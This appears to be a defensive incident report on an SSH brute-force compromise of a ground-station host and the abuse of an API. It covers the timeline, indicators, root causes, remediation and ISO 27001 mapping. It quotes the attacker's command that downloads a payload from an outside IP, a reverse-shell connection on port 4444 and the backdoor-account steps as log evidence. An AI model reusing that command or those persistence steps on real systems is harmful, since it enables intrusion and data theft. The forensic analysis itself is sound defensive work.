# Incident Report – Compromise of gs-paris-01 and the Skynopy API

**Sources:** `auth.log` (186 lines), `firewall.log` (6 lines), `api_access.log` (62 lines)
**Period:** 13 Mar 2026 08:46 – 14 Mar 2026 03:06 (log timestamps; the API log is in UTC, and the auth and firewall logs have no timezone, so UTC is assumed)
**Severity:** Critical. A root-level host compromise with persistence, a full data export and tampering with operational data.

## 1. Summary

At 02:28 on 14 March an external attacker (185.220.101.47) got into `gs-paris-01` as `svc-deploy`. They did it by password brute-force against SSH, which was open to the whole internet. `svc-deploy` has unrestricted sudo, so the attacker became root straight away.

They downloaded a payload, created a backdoor admin account with their own SSH key, and opened an outbound connection to a C2 server on port 4444. From the same IP they then used the API (the logs show no login) to read the contacts of every operator. They also exported the entire dataset (about 15 MB) and deleted and created contacts.


## 2. Timeline (10 key events)

| # | Time | Event |
|---|---|---|
| 1 | 13 Mar 11:53 | **Suspicious.** 198.51.100.77 logs in to the API with a browser (every other client uses the SDK) and reads the pass schedule and contact 88213. Not proven to be hostile, but contact 88213 is later deleted by the attacker. |
| 2 | 14 Mar 02:01–02:27 | **Brute force.** 118 failed SSH logins from 185.220.101.47 (root, postgres, ubuntu, jenkins, deploy, svc-deploy and others). |
| 3 | 14 Mar 02:28–02:29 | **Initial access and root.** `Accepted password for svc-deploy`, then `sudo /bin/bash` gives a root shell. |
| 4 | 14 Mar 02:30:06 | **Payload.** `sudo wget http://193.42.33.14/x -O /tmp/.s`. The firewall allows the outbound request. |
| 5 | 14 Mar 02:30:28–43 | **Persistence.** User `sysmon` created and added to sudo, and the key `attacker@kali` added to its `authorized_keys`. |
| 6 | 14 Mar 02:45:10–28 | **Enumeration.** The attacker, using `python-requests`, lists `/operators` and the contacts of operators 1–28 at about 1 request per second. |
| 7 | 14 Mar 02:45:27–32 | **Access control bypass.** `/admin/users` returns 403, then 200 five seconds later. No login appears in the logs. |
| 8 | 14 Mar 02:45:36 | **Exfiltration.** `GET /admin/export?scope=all` returns 15,728,640 bytes (15 MB). |
| 9 | 14 Mar 02:45:41–52 | **Tampering.** Contacts 88213, 88240 and 88301 are deleted and one contact is created. |
| 10 | 14 Mar 02:50:33 | **C2.** The host connects outbound to 193.42.33.14:4444 (consistent with a reverse shell). The `svc-deploy` session ends at 03:06, and the `sysmon` backdoor remains. |

## 3. Indicators of compromise

**Network**
- 185.220.101.47: brute-force, SSH login, API abuse. This address is a known Tor exit relay.
- 45.148.10.102: earlier SSH probing, so likely the same campaign.
- 193.42.33.14: payload host (HTTP 80, `/x`) and C2 (TCP 4444).
- 198.51.100.77: suspicious API client, to be investigated.

**Host**
- A new user `sysmon` (UID 1004) in the sudo group.
- The key `ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIK3t0rPa9f attacker@kali` in `/home/sysmon/.ssh/authorized_keys`.
- The hidden file `/tmp/.s`.
- A `svc-deploy` session from 02:28 to 03:06 on 14 March, with `sudo /bin/bash`.

**Application**
- The User-Agent `python-requests/2.31.0` against `/api/v1/*`.
- Sequential `/operators/N/contacts` requests, `/admin/users` and `/admin/export?scope=all`.
- DELETE requests on contacts 88213, 88240 and 88301.

## 4. Root causes

1. SSH is reachable from anywhere with password authentication enabled.
2. The service account `svc-deploy` has a guessable password and unrestricted sudo.
3. There is no brute-force protection. 118 failed attempts in 27 minutes triggered no lockout, fail2ban or alert.
4. Outbound traffic is unfiltered, so the payload download and the C2 on port 4444 were both allowed.
5. The API has weak access control. `/admin/*` became reachable, with no visible login, for an IP that did no authentication, and one operator-level account can list every operator's data (an IDOR-style flaw).
6. Nothing alerted on the exfiltration of 15 MB or on the creation of a sudo user.

## 5. Remediation

**Short-term (0–72 h)**
1. Isolate `gs-paris-01`. Take a memory and disk image first, because the host cannot be trusted. Rebuild it from a known-good image rather than cleaning it.
2. Block 185.220.101.47, 45.148.10.102 and 193.42.33.14 at the perimeter, and block outbound port 4444.
3. Remove the `sysmon` user and the attacker's key, and look for other persistence (cron, systemd units, other authorized_keys, `/tmp/.s`).
4. Rotate every secret that was on the host or reachable from it: the `svc-deploy` password, SSH keys, API tokens and signing keys, database credentials, and `aurelie`'s credentials as a precaution. Invalidate all API sessions.
5. Turn off SSH password authentication (`PasswordAuthentication no`) and `PermitRootLogin`. Restrict SSH to a VPN or bastion.
6. Review the API: restore deleted contacts 88213, 88240 and 88301 from backup, verify and remove the forged contact, and check satellite pass schedules for tampering before anyone acts on them.
7. Treat the 15 MB export as a breach of operator data. Involve legal and the DPO, and assess the notification duty (GDPR 72 h to the CNIL if personal data is included; also contractual duties to the operators).
8. Investigate 198.51.100.77 and the way `/admin/users` became accessible.

**Long-term**
- Put SSH behind a bastion with MFA and key-only authentication. Add fail2ban or similar rate limiting.
- Apply least privilege: `svc-deploy` gets only the specific commands it needs, uses key-based authentication, and its use is monitored.
- Default-deny egress with an allow-list, and monitor DNS and outbound connections.
- Fix API authorization (per-object and per-role checks on `/operators/*` and `/admin/*`), add rate limits, short-lived tokens, and alerts on bulk export and DELETE.
- Centralize logs in a SIEM with alerts on: more than 10 failed SSH logins in 5 minutes, a successful login after failures, new users or sudo group changes, and outbound traffic to unknown hosts.
- Add EDR or file-integrity monitoring on servers, and run regular vulnerability scans and pen-tests.
- Keep immutable backups and test restores. Write and rehearse an incident-response plan.

## 6. Link to ISO/IEC 27001:2022 (Annex A)

| Control | Finding addressed |
|---|---|
| **A.5.15 / A.5.18 Access control and access rights** | An over-privileged service account and API authorization failures (`/admin/*`, cross-operator data). |
| **A.8.2 Privileged access rights** | `svc-deploy` was able to run `sudo bash`. |
| **A.8.5 Secure authentication** | Password-based SSH with a weak password, and no MFA. |
| **A.8.20 / A.8.22 Network security and segregation** | SSH exposed to the internet and unrestricted egress to a C2. |
| **A.8.15 / A.8.16 Logging and monitoring** | No alert on 118 failures, a new sudo user or the 15 MB export. |
| **A.8.7 / A.8.9 Protection against malware and configuration management** | A payload was downloaded and run, and hardening of SSH and sudo is missing. |
| **A.5.24–A.5.28 Incident management** | Preparation, assessment and learning, and evidence collection. |
| **A.5.29 / A.8.13 Continuity and backup** | Restoring the tampered data. |

## 7. Limits of this analysis

- These are only three log files. The commands run inside the root shell, the content of `/tmp/.s` and what the payload did are unknown.
- How the attacker got past the 403 on `/admin/users`, and which token they used, cannot be determined from these logs.
- The role of 198.51.100.77 is a hypothesis.
- The timezone of auth.log and firewall.log is assumed to be the same as the API log.
